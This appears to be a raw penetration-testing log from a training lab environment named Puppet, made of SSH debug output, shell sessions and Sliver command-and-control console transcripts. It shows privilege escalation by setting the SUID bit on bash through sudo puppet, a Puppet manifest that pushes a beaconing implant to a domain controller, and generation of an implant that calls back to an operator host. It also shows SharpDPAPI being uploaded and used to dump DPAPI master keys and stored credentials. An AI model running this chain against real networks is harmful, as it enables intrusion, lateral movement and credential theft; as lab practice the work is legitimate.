debug1: Offering public key: ./ed25519 ED25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw explicit
debug3: send packet: type 50
debug2: we sent a publickey packet, wait for reply
debug3: receive packet: type 60
debug1: Server accepts key: ./ed25519 ED25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw explicit
debug3: sign_and_send_pubkey: using publickey-hostbound-v00@openssh.com with ED25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw
debug3: sign_and_send_pubkey: signing using ssh-ed25519 SHA256:MRGg+7Yuv9V3iIge9zYv+Z2Vf/pn4UIe4QnJNvEFSGw
Enter passphrase for key './ed25519': 
debug3: send packet: type 50
debug3: receive packet: type 52
Authenticated to 127.0.0.1 ([127.0.0.1]:2222) using "publickey".
debug1: channel 0: new session [client-session] (inactive timeout: 0)
debug3: ssh_session2_open: channel_new: 0 (tty)
debug2: channel 0: send open
debug3: send packet: type 90
debug1: Requesting no-more-sessions@openssh.com
debug3: send packet: type 80
debug1: Entering interactive session.
debug1: pledge: filesystem
debug3: client_repledge: enter
debug2: client_loop: session QoS is now interactive
debug2: fd 3 setting TCP_NODELAY
debug3: set_sock_tos: set socket 3 IP_TOS 0xb8
debug3: receive packet: type 80
debug1: client_input_global_request: rtype hostkeys-00@openssh.com want_reply 0
debug3: client_input_hostkeys: received RSA key SHA256:lZEMFt4la6pkZ7TtooR38VMRL0cMfRqReuG2S1MVVZc
debug3: client_input_hostkeys: received ECDSA key SHA256:jX8JLcN2a7gSzMZ9JuizCgsZcCBrl9UhQ6KxLPx2yBU
debug3: client_input_hostkeys: received ED25519 key SHA256:i9tMA6FNxAdTs8Lzmp6yEKKJG6Hndq4/JLGf05lOBMs
debug3: put_host_port: [127.0.0.1]:2222
debug1: client_input_hostkeys: searching /home/neo/.ssh/known_hosts for [127.0.0.1]:2222 / (none)
debug3: hostkeys_foreach: reading file "/home/neo/.ssh/known_hosts"
debug3: hostkeys_find: found ssh-ed25519 key under different name/addr at /home/neo/.ssh/known_hosts:1
debug3: hostkeys_find: found ssh-ed25519 key at /home/neo/.ssh/known_hosts:2
debug1: client_input_hostkeys: searching /home/neo/.ssh/known_hosts2 for [127.0.0.1]:2222 / (none)
debug1: client_input_hostkeys: hostkeys file /home/neo/.ssh/known_hosts2 does not exist
debug3: client_input_hostkeys: 3 server keys: 2 new, 18446744073709551615 retained, 2 incomplete match. 0 to remove
debug1: client_input_hostkeys: host key found matching a different name/address, skipping UserKnownHostsFile update
debug3: client_repledge: enter
debug3: receive packet: type 4
debug1: Remote: /home/svc_puppet_lin_t1@puppet.vl/.ssh/authorized_keys:1: key options: agent-forwarding port-forwarding pty user-rc x11-forwarding
debug3: receive packet: type 4
debug1: Remote: /home/svc_puppet_lin_t1@puppet.vl/.ssh/authorized_keys:1: key options: agent-forwarding port-forwarding pty user-rc x11-forwarding
debug3: receive packet: type 91
debug2: channel_input_open_confirmation: channel 0: callback start
debug2: client_session2_setup: id 0
debug2: channel 0: request pty-req confirm 1
debug3: send packet: type 98
debug1: Sending environment.
debug3: Ignored env SHELL
debug3: Ignored env QT_ACCESSIBILITY
debug3: Ignored env POWERSHELL_UPDATECHECK
debug3: Ignored env I3SOCK
debug3: Ignored env POWERSHELL_TELEMETRY_OPTOUT
debug3: Ignored env SSH_AUTH_SOCK
debug3: Ignored env DOTNET_CLI_TELEMETRY_OPTOUT
debug3: Ignored env DESKTOP_SESSION
debug3: Ignored env XCURSOR_SIZE
debug3: Ignored env XDG_SEAT
debug3: Ignored env PWD
debug3: Ignored env XDG_SESSION_DESKTOP
debug3: Ignored env LOGNAME
debug3: Ignored env XDG_SESSION_TYPE
debug3: Ignored env GPG_AGENT_INFO
debug3: Ignored env COMMAND_NOT_FOUND_INSTALL_PROMPT
debug3: Ignored env GDM_LANG
debug3: Ignored env HOME
debug3: Ignored env USERNAME
debug1: channel 0: setting env LANG = "en_US.UTF-8"
debug2: channel 0: request env confirm 0
debug3: send packet: type 98
debug3: Ignored env XDG_CURRENT_DESKTOP
debug3: Ignored env SWAYSOCK
debug3: Ignored env WAYLAND_DISPLAY
debug3: Ignored env XDG_SESSION_CLASS
debug3: Ignored env USER
debug3: Ignored env DISPLAY
debug3: Ignored env SHLVL
debug3: Ignored env XDG_VTNR
debug3: Ignored env XDG_SESSION_ID
debug3: Ignored env XDG_RUNTIME_DIR
debug3: Ignored env PATH
debug3: Ignored env GDMSESSION
debug3: Ignored env XDG_SESSION_EXTRA_DEVICE_ACCESS
debug3: Ignored env DBUS_SESSION_BUS_ADDRESS
debug3: Ignored env TERM
debug1: channel 0: setting env COLORTERM = "truecolor"
debug2: channel 0: request env confirm 0
debug3: send packet: type 98
debug3: Ignored env OLDPWD
debug3: Ignored env LS_COLORS
debug3: Ignored env LESS_TERMCAP_mb
debug3: Ignored env LESS_TERMCAP_md
debug3: Ignored env LESS_TERMCAP_me
debug3: Ignored env LESS_TERMCAP_so
debug3: Ignored env LESS_TERMCAP_se
debug3: Ignored env LESS_TERMCAP_us
debug3: Ignored env LESS_TERMCAP_ue
debug3: Ignored env MANROFFOPT
debug3: Ignored env EDITOR
debug3: Ignored env VISUAL
debug3: Ignored env INPUTRC
debug3: Ignored env _
debug2: channel 0: request shell confirm 1
debug3: send packet: type 98
debug2: channel_set_xtype: labeled channel 0 as session:shell (inactive timeout 0)
debug3: client_repledge: enter
debug1: pledge: fork
debug2: channel_input_open_confirmation: channel 0: callback done
debug2: channel 0: open confirm rwindow 0 rmax 32768
debug3: receive packet: type 99
debug2: channel_input_status_confirm: type 99 id 0
debug2: PTY allocation request accepted on channel 0
debug2: channel 0: rcvd adjust 2097152
debug3: receive packet: type 99
debug2: channel_input_status_confirm: type 99 id 0
debug2: shell request accepted on channel 0
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-138-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Thu Oct  1 03:04:27 AM UTC 2026

  System load:           0.0
  Usage of /:            73.5% of 9.75GB
  Memory usage:          9%
  Swap usage:            0%
  Processes:             159
  Users logged in:       0
  IPv4 address for eth0: 10.13.38.33
  IPv6 address for eth0: dead:beef::a0de:adff:fe11:c1d4

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status

The list of available updates is more than a week old.
To check for new updates run: sudo apt update

Last login: Sat Oct 12 18:18:52 2024 from 10.8.0.101
svc_puppet_lin_t1@puppet.vl@puppet:~$ debug3: obfuscate_keystroke_timing: starting: interval ~20ms
ls
svc_puppet_lin_t1@puppet.vl@puppet:~$ ls
svc_puppet_lin_t1@puppet.vl@puppet:~$ pwd
/home/svc_puppet_lin_t1@puppet.vl
svc_puppet_lin_t1@puppet.vl@puppet:~$ debug3: obfuscate_keystroke_timing: stopping: chaff time expired (0 chaff packets sent)
```

```jsx
…/prolab/Puppet ✗ ssh -o PreferredAuthentications=publickey \
    -o PasswordAuthentication=no \
    -o IdentitiesOnly=yes \
    -i ./ed25519 \
    -p 2222 \
    -l 'svc_puppet_lin_t1@puppet.vl' \
    127.0.0.1
Enter passphrase for key './ed25519': 
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-138-generic x86_64)

 System information as of Thu Oct  1 03:07:06 AM UTC 2026

  System load:           0.08
  Usage of /:            73.5% of 9.75GB
  Memory usage:          9%
  Swap usage:            0%
  Processes:             158
  Users logged in:       0
  IPv4 address for eth0: 10.13.38.33
  IPv6 address for eth0: dead:beef::a0de:adff:fe11:c1d4

The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Thu Oct  1 03:04:28 2026 from 172.16.40.50
svc_puppet_lin_t1@puppet.vl@puppet:~$
```

```jsx
svc_puppet_lin_t1@puppet.vl@puppet:~$ pwd
/home/svc_puppet_lin_t1@puppet.vl
svc_puppet_lin_t1@puppet.vl@puppet:~$ ls -ls
total 0
svc_puppet_lin_t1@puppet.vl@puppet:~$ whoami
pwd
hostname
svc_puppet_lin_t1@puppet.vl
/home/svc_puppet_lin_t1@puppet.vl
puppet.puppet.vl
svc_puppet_lin_t1@puppet.vl@puppet:~$ cd ..
svc_puppet_lin_t1@puppet.vl@puppet:/home$ ls
localadm  sliver  svc_puppet_lin_t1@puppet.vl
svc_puppet_lin_t1@puppet.vl@puppet:/home$ cd sliver/
-bash: cd: sliver/: Permission denied
svc_puppet_lin_t1@puppet.vl@puppet:/home$ sudo -l
sudo: unable to resolve host puppet.puppet.vl: Temporary failure in name resolution
Matching Defaults entries for svc_puppet_lin_t1@puppet.vl on puppet:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User svc_puppet_lin_t1@puppet.vl may run the following commands on puppet:
    (ALL) NOPASSWD: /usr/bin/puppet
svc_puppet_lin_t1@puppet.vl@puppet:/home$ sudo puppet apply -e "exec { '/bin/sh -c \"chmod u+s /bin/bash\"': }"

bash -p
sudo: unable to resolve host puppet.puppet.vl: Temporary failure in name resolution

bash -p
Notice: Compiled catalog for puppet.puppet.vl in environment production in 0.03 seconds
Notice: /Stage[main]/Main/Exec[/bin/sh -c "chmod u+s /bin/bash"]/returns: executed successfully
Notice: Applied catalog in 0.02 seconds
svc_puppet_lin_t1@puppet.vl@puppet:/home$ ls -l /bin/bash
-rwsr-xr-x 1 root root 1396520 Mar 14  2024 /bin/bash
svc_puppet_lin_t1@puppet.vl@puppet:/home$ /bin/bash -p
bash-5.1# id
uid=451001132(svc_puppet_lin_t1@puppet.vl) gid=451000513(domain users@puppet.vl) euid=0(root) groups=451000513(domain users@puppet.vl),451001133(admins_t1@puppet.vl)
bash-5.1# 
```

```jsx
bash-5.1# cat /root/flag.txt
PUPPET{c093652c9a73eaee0b43e039a04eff77}
bash-5.1# mkdir -p /etc/puppet/code/environments/production/manifests
bash-5.1# cat > /etc/puppet/code/environments/production/manifests/site.pp <<'EOF'
node 'dc01.puppet.vl' {
  exec { 'pwned':
    command   => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
    logoutput => true,
  }
}

node default {
  notify { 'This is the default node': }
}
EOF
bash-5.1# puppet parser validate /etc/puppet/code/environments/production/manifests/site.pp
bash-5.1# cat /etc/puppet/code/environments/production/manifests/site.pp
node 'dc01.puppet.vl' {
  exec { 'pwned':
    command   => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
    logoutput => true,
  }
}

node default {
  notify { 'This is the default node': }
}
bash-5.1# tail -f /var/log/puppetlabs/puppet/puppet.log
tail: cannot open '/var/log/puppetlabs/puppet/puppet.log' for reading: No such file or directory
tail: no files remaining
bash-5.1# bash-5.1# cat /root/flag.txt
PUPPET{c093652c9a73eaee0b43e039a04eff77}
bash-5.1# mkdir -p /etc/puppet/code/environments/production/manifests
bash-5.1# cat > /etc/puppet/code/environments/production/manifests/site.pp <<'EOF'
node 'dc01.puppet.vl' {
  exec { 'pwned':
    command   => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
    logoutput => true,
  }
}

bash-5.1#
```

https://github.com/Flangvik/SharpCollection

```jsx
sliver (BLUSHING_ERROR) > sessions

 ID         Transport   Remote Address       Hostname   Username                   Operating System   Health  
========== =========== ==================== ========== ========================== ================== =========
 07f7ec30   mtls        172.16.40.50:49980   File01     PUPPET\svc_puppet_win_t1   windows/amd64      [ALIVE] 
 59586395   mtls        172.16.40.50:49949   File01     NT AUTHORITY\SYSTEM        windows/amd64      [ALIVE] 
 7c1d4410   mtls        172.16.40.50:49786   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 
 8d46fa29   mtls        172.16.40.50:49904   File01     <err>                      windows/amd64      [ALIVE] 
 97ca4651   mtls        172.16.40.50:49903   File01     <err>                      windows/amd64      [ALIVE] 
 b3c5c744   mtls        172.16.40.50:49787   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 
 ba34b47a   mtls        172.16.40.50:49979   File01     PUPPET\svc_puppet_win_t1   windows/amd64      [ALIVE] 
 c0ccf210   mtls        172.16.40.50:49785   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 

sliver (BLUSHING_ERROR) > use 07f7ec30-3880-4566-aed4-59e377dd5cd0

[*] Active session BLUSHING_ERROR (07f7ec30-3880-4566-aed4-59e377dd5cd0)

sliver (BLUSHING_ERROR) > execute -o -- arp -a

sliver (BLUSHING_ERROR) > upload /home/neo/tools/SharpCollection/NetFramework_4.7_x64/SharpDPAPI.exe c:\users\public\SharpDPAPI.exe

[*] Wrote file to C:\Windows\system32\userspublicSharpDPAPI.exe

sliver (BLUSHING_ERROR) > 
sliver (BLUSHING_ERROR) > execute -o -- "c:\users\public\SharpDPAPI.exe" machinetriage

[!] rpc error: code = Unknown desc = exec: "c:\\users\\public\\SharpDPAPI.exe": file does not exist
sliver (BLUSHING_ERROR) > upload /home/neo/tools/SharpCollection/NetFramework_4.7_x64/SharpDPAPI.exe C:/Users/Public/SharpDPAPI.exe

[*] Wrote file to C:\Users\Public\SharpDPAPI.exe

sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -NoProfile -Command "Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullName,Length"

 ⠋  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa ⠙  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa ⠹  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa ⠸  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa ⠼  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa ⠴  Executing powershell.exe -NoProfile -Command Get-Item 'C:\Users\Public\SharpDPAPI.exe' | Select-Object FullNa[*] Output:

FullName                       Length
--------                       ------
C:\Users\Public\SharpDPAPI.exe 155136

 ID         Name             Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      29s             52s           
 27bd2d30   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m13s           11s           
 4c206bf9   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      58s             24s           
 dc86af3a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      22s             1m4s          
 b9247898   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m11s           5s            
 1e9d0f42   BLUSHING_ERROR   mtls        File01     <err>                      windows/amd64      44s             27s           
 71cf3aa8   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      56s             26s           
 c4a78200   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      51s             18s           
 072cf2a4   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1s              1m28s         
 dc60aeba   BLUSHING_ERROR   mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      31s             30s           

sliver (BLUSHING_ERROR) > generate beacon --mtls 172.16.40.200:8443 --os windows --arch amd64 --save /tmp/update.exe

[*] Generating new windows/amd64 beacon implant binary (1m0s)
[*] Symbol obfuscation is enabled
[*] Build completed in 2m34s
[*] Implant saved to /tmp/update.exe

 ID         Name             Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      18s             57s           
 27bd2d30   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      5s              1m3s          
 4c206bf9   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      25s             53s           
 dc86af3a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      57s             21s           
 b9247898   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      55s             29s           
 1e9d0f42   BLUSHING_ERROR   mtls        File01     <err>                      windows/amd64      1m8s            18s           
 71cf3aa8   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      42s             23s           
 c4a78200   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      33s             29s           
 072cf2a4   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      33s             51s           
 dc60aeba   BLUSHING_ERROR   mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      54s             6s            

sliver (BLUSHING_ERROR) > use dc60aeba

[*] Active beacon BLUSHING_ERROR (dc60aeba-a349-4cfd-82de-5c04fcadf299)

sliver (BLUSHING_ERROR) > upload /tmp/update.exe //file01.puppet.vl/files/update.exe

[*] Tasked beacon BLUSHING_ERROR (31962af7)

sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -NoProfile -Command "Test-Path '\\file01.puppet.vl\files\update.exe'"

⚠️  Using --output in beacon mode, if the command blocks the task will never complete

[*] Tasked beacon BLUSHING_ERROR (54200600)

 ID         State       Message Type   Created                         Sent                            Completed                     
========== =========== ============== =============================== =============================== ===============================
 54200600   pending     Execute        Wed, 30 Sep 2026 23:48:08 EDT                                                                 
 31962af7   pending     Upload         Wed, 30 Sep 2026 23:48:01 EDT                                                                 
 f77ee7c1   completed   OpenSession    Wed, 30 Sep 2026 22:56:55 EDT   Wed, 30 Sep 2026 22:57:18 EDT   Wed, 30 Sep 2026 22:57:18 EDT 
 e3170d85   completed   OpenSession    Wed, 30 Sep 2026 22:56:30 EDT   Wed, 30 Sep 2026 22:57:18 EDT   Wed, 30 Sep 2026 22:57:18 EDT 

 ID         Name             Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      46s             18s           
 27bd2d30   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      42s             30s           
 4c206bf9   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      42s             44s           
 dc86af3a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      40s             30s           
 b9247898   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m24s           17s           
 1e9d0f42   BLUSHING_ERROR   mtls        File01     <err>                      windows/amd64      4s              1m25s         
 71cf3aa8   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      2s              59s           
 c4a78200   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1m17s           1s            
 072cf2a4   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1m1s            11s           
 dc60aeba   BLUSHING_ERROR   mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      1m17s           5s            

[+] BLUSHING_ERROR completed task 31962af7

[*] Wrote file to \\file01.puppet.vl\files\update.exe

[+] BLUSHING_ERROR completed task 54200600

[*] Output:
False

 ID         Name             Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================ =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m8s            4s            
 27bd2d30   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m4s            8s            
 4c206bf9   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1s              1m10s         
 dc86af3a   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      1m2s            8s            
 b9247898   BLUSHING_ERROR   mtls        File01     PUPPET\bruce.smith         windows/amd64      19s             1m10s         
 1e9d0f42   BLUSHING_ERROR   mtls        File01     <err>                      windows/amd64      26s             1m3s          
 71cf3aa8   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      24s             37s           
 c4a78200   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      20s             49s           
 072cf2a4   BLUSHING_ERROR   mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      0s              1m3s          
 dc60aeba   BLUSHING_ERROR   mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      8s              8s            

[*] Beacon 4a4a3013 THUNDERING_BODY - 172.16.40.5:51156 (DC01) - windows/amd64 - Wed, 30 Sep 2026 23:49:49 EDT

sliver (BLUSHING_ERROR) > execute -o -- powershell.exe -NoProfile -Command "Get-ChildItem '\\file01.puppet.vl\files' -Force | Select-Object Name,Length,FullName"

 ⠋  Executing powershell.exe -NoProfile -Command Get-ChildItem '\file01.puppet.vl\files' -Force | Select-Object N[*] Tasked beacon BLUSHING_ERROR (2c7d5f9b)

 ID         Name              Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================= =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      49s             33s           
 27bd2d30   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      47s             30s           
 4c206bf9   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      3s              1m10s         
 dc86af3a   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      1m0s            5s            
 b9247898   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      1m23s           6s            
 1e9d0f42   BLUSHING_ERROR    mtls        File01     <err>                      windows/amd64      25s             1m2s          
 71cf3aa8   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      26s             36s           
 c4a78200   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1s              1m17s         
 072cf2a4   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1m4s            1s            
 dc60aeba   BLUSHING_ERROR    mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      1m12s           1m12s         
 4a4a3013   THUNDERING_BODY   mtls        DC01       PUPPET\svc_puppet_win_t0   windows/amd64      42s             39s           

[+] BLUSHING_ERROR completed task 2c7d5f9b

[*] Output:
[*] Stderr:
Get-ChildItem : Cannot find path 'C:\file01.puppet.vl\files' because it does not exist.
At line:1 char:1
+ Get-ChildItem '\file01.puppet.vl\files' -Force | Select-Object Name,L ...
+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : ObjectNotFound: (C:\file01.puppet.vl\files:String) [Get-ChildItem], 
    ItemNotFoundException
    + FullyQualifiedErrorId : PathNotFound,Microsoft.PowerShell.Commands.GetChildItemCommand
 
[!] Exited with status 1!

```jsx
sliver > beacons 

 ID         Name              Transport   Hostname   Username                   Operating System   Last Check-In   Next Check-In 
========== ================= =========== ========== ========================== ================== =============== ===============
 77d51b91   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      1m1s            19s           
 27bd2d30   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      2s              1m1s          
 4c206bf9   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      28s             59s           
 dc86af3a   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      48s             23s           
 b9247898   BLUSHING_ERROR    mtls        File01     PUPPET\bruce.smith         windows/amd64      13s             51s           
 1e9d0f42   BLUSHING_ERROR    mtls        File01     <err>                      windows/amd64      43s             17s           
 71cf3aa8   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1m10s           18s           
 c4a78200   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      1m15s           5s            
 072cf2a4   BLUSHING_ERROR    mtls        File01     NT AUTHORITY\SYSTEM        windows/amd64      2s              1m11s         
 dc60aeba   BLUSHING_ERROR    mtls        File01     PUPPET\svc_puppet_win_t1   windows/amd64      1m9s            1s            
 4a4a3013   THUNDERING_BODY   mtls        DC01       PUPPET\svc_puppet_win_t0   windows/amd64      18s             47s           
 ad7b3595   THUNDERING_BODY   mtls        DC01       PUPPET\svc_puppet_win_t0   windows/amd64      1m0s            29s           
 53447682   THUNDERING_BODY   mtls        DC01       PUPPET\svc_puppet_win_t0   windows/amd64      42s             29s           
 d9c9111e   THUNDERING_BODY   mtls        DC01       PUPPET\svc_puppet_win_t0   windows/amd64      45s             30s           

sliver > use d9c9111e-86e4-4d33-a873-eacfba6f7fa1

[*] Active beacon THUNDERING_BODY (d9c9111e-86e4-4d33-a873-eacfba6f7fa1)

sliver (THUNDERING_BODY) > sessions 

 ID         Transport   Remote Address       Hostname   Username                   Operating System   Health  
========== =========== ==================== ========== ========================== ================== =========
 07f7ec30   mtls        172.16.40.50:49980   File01     PUPPET\svc_puppet_win_t1   windows/amd64      [ALIVE] 
 2d3aeb0d   mtls        172.16.40.5:51173    DC01       PUPPET\svc_puppet_win_t0   windows/amd64      [ALIVE] 
 59586395   mtls        172.16.40.50:49949   File01     NT AUTHORITY\SYSTEM        windows/amd64      [ALIVE] 
 7c1d4410   mtls        172.16.40.50:49786   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 
 8d46fa29   mtls        172.16.40.50:49904   File01     <err>                      windows/amd64      [ALIVE] 
 97ca4651   mtls        172.16.40.50:49903   File01     <err>                      windows/amd64      [ALIVE] 
 b3c5c744   mtls        172.16.40.50:49787   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 
 ba34b47a   mtls        172.16.40.50:49979   File01     PUPPET\svc_puppet_win_t1   windows/amd64      [ALIVE] 
 c0ccf210   mtls        172.16.40.50:49785   File01     PUPPET\bruce.smith         windows/amd64      [ALIVE] 
 ea7ff717   mtls        172.16.40.5:51245    DC01       PUPPET\svc_puppet_win_t0   windows/amd64      [ALIVE] 

sliver (THUNDERING_BODY) > use ea7ff717-f8f8-4a53-8fbc-a9f909806d4e

[*] Active session THUNDERING_BODY (ea7ff717-f8f8-4a53-8fbc-a9f909806d4e)

sliver (THUNDERING_BODY) > upload /home/neo/tools/SharpCollection/NetFramework_4.7_x64/SharpDPAPI.exe c:\users\public\SharpDPAPI.exe

sliver (THUNDERING_BODY) > execute -o -- "C:\Windows\system32\userspublicSharpDPAPI.exe" machinetriage

  __                 _   _       _ ___ 
 (_  |_   _. ._ ._  | \ |_) /\  |_) |  
 __) | | (_| |  |_) |_/ |  /--\ |  _|_ 
                |                      
  v1.12.0                               

[*] Action: Machine DPAPI Credential, Vault, and Certificate Triage

[*] Elevating to SYSTEM via token duplication for LSA secret retrieval
[*] RevertToSelf()

[*] Secret  : DPAPI_SYSTEM
[*]    full: F55461801C15D867EA56A3BF183977FA6301E601CD30040C9B9008515A1855D614A6831EF1986886
[*]    m/u : F55461801C15D867EA56A3BF183977FA6301E601 / CD30040C9B9008515A1855D614A6831EF1986886

[*] SYSTEM master key cache:

{154c35ab-34b7-4919-ad12-9f75c53de887}:8C681F5144105BF6DB9972A205EBF03899204666
{16ce0746-d7db-4885-9b77-d1418640bfce}:0779112B7A1588F460A7A55723A2D508169C447F
{1762fb49-daaa-41a5-b777-67d3ceae8f8d}:0C4B09075E42E044C01E8FF01A704F8C9802C989
{5e9b6029-22ff-4a5b-ab30-f889a97ee8f5}:917DBE566921755FABA571EA534EE5DFBC153E90
{8166ddb2-5224-403e-8a1a-4d02295bdd8a}:11A80EA8DD93C2DD164FC23DF43357AD2E535C39
{9d57486a-c46a-4e8e-ad1a-1be681975e82}:AECC88C369DA6D6229D6977CAAE8797E9FE4B339
{b4245ac6-30ec-4c77-8f85-7a6ca4cea866}:D71CF331A64CE5752A9D9DF44B6B7BE2424D49AE
{63ae5891-bded-4f6b-8c36-f43f1b65738c}:14E5EF96E960355395231657A3951F89FCC17A14
{6cdf826d-e866-4710-ab78-a891d59e20ef}:DFA4DE570ABE63125B03088A6C5C91B77C74DA42
{c21bc15e-f014-4edb-bbb9-f98b326a25ee}:790A4BCC5D80C3715E4DB102529FC56A799CCF38
{e2de4c34-3c46-411f-91cb-ab2c9cd2f205}:8819EE03468A4B376AE0FD5EBAEE4471F7AACE80

[*] Triaging System Credentials

Folder       : C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials

  CredFile           : 39FAB9BA3A19E88594B1D50B5E44AAA4

    guidMasterKey    : {63ae5891-bded-4f6b-8c36-f43f1b65738c}
    size             : 592
    flags            : 0x20000000 (CRYPTPROTECT_SYSTEM)
    algHash/algCrypt : 32782 (CALG_SHA_512) / 26128 (CALG_AES_256)
    description      : Local Credential Data

    LastWritten      : 4/22/2025 11:43:03 PM
    TargetName       : Domain:batch=TaskScheduler:Task:{ACFD7F3B-51A4-4B11-8428-F287E956EC4C}
    TargetAlias      : 
    Comment          : 
    UserName         : PUPPET\root
    Credential       : PUPPET{8b6626457fbee7a7e2b74a2aa6754aa9}

Folder       : C:\Windows\ServiceProfiles\LocalService\AppData\Local\Microsoft\Credentials

